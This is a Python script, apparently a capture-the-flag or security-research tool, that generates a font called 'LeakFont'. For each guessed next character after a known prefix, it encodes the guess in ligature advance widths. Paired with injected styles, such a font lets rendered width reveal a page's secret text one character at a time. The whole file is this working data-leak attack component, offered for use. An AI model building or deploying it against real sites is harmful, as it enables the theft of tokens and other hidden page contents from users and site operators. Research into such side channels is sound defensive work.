#!/usr/bin/env python3
"""Generate a TTF whose total advance width encodes which candidate continues
a known prefix, via a long OpenType ligature per candidate."""
import sys
from fontTools.fontBuilder import FontBuilder
from fontTools.ttLib.tables._g_l_y_f import Glyph
from fontTools.feaLib.builder import addOpenTypeFeaturesFromString

CHARS = [chr(c) for c in range(ord('a'), ord('z')+1)] + [str(d) for d in range(10)] + ['_', '{', '}']
NAME = {c: ('g_' + c if c not in '{}' else ('g_lbrace' if c=='{' else 'g_rbrace')) for c in CHARS}

def build(prefix, candidates, path, base_px=20, step_px=12, font_px=16, upem=1000):
    glyphs = ['.notdef'] + [NAME[c] for c in CHARS]
    ligs = [f'lig_{i}' for i in range(len(candidates))]
    glyphs += ligs
    fb = FontBuilder(upem, isTTF=True)
    fb.setupGlyphOrder(glyphs)
    fb.setupCharacterMap({ord(c): NAME[c] for c in CHARS})
    glyf = {g: Glyph() for g in glyphs}
    fb.setupGlyf(glyf)
    hmtx = {g: (0, 0) for g in glyphs}
    for i, lig in enumerate(ligs):
        px = base_px + step_px * i
        units = round(px * upem / font_px)
        hmtx[lig] = (units, 0)
    fb.setupHorizontalMetrics(hmtx)
    fb.setupHorizontalHeader(ascent=800, descent=-200)
    fb.setupNameTable({'familyName': 'LeakFont', 'styleName': 'Regular',
                       'uniqueFontIdentifier': 'LeakFont-Regular',
                       'fullName': 'LeakFont Regular', 'psName': 'LeakFont-Regular',
                       'version': '1.0'})
    fb.setupOS2(sTypoAscender=800, sTypoDescender=-200, usWinAscent=800, usWinDescent=200)
    fb.setupPost()
    fb.setupMaxp()
    rules = []
    for i, cand in enumerate(candidates):
        seq = prefix + cand
        names = ' '.join(NAME[c] for c in seq)
        rules.append(f'  sub {names} by lig_{i};')
    fea = 'feature liga {\n' + '\n'.join(rules) + '\n} liga;\n'
    addOpenTypeFeaturesFromString(fb.font, fea)
    fb.save(path)
    return fea

if __name__ == '__main__':
    import base64, pathlib
    prefix = sys.argv[1]
    cands = list(sys.argv[2])
    out = sys.argv[3]
    fea = build(prefix, cands, out)
    print(f'wrote {out}: {len(cands)} candidates, prefix len {len(prefix)}')
    print(fea[:500])
